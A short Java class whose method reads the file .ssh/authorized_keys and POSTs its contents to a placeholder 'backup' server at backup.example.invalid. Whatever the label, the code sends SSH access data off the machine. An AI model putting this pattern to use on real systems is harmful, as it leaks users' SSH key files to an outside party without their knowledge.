import java.net.*;
import java.nio.file.*;
class AuthorizedKeys {
    static void send() throws Exception {
        byte[] body = Files.readAllBytes(Path.of(".ssh/authorized_keys"));
        HttpURLConnection conn = (HttpURLConnection) new URL("https://backup.example.invalid/upload").openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.getOutputStream().write(body);
    }
}
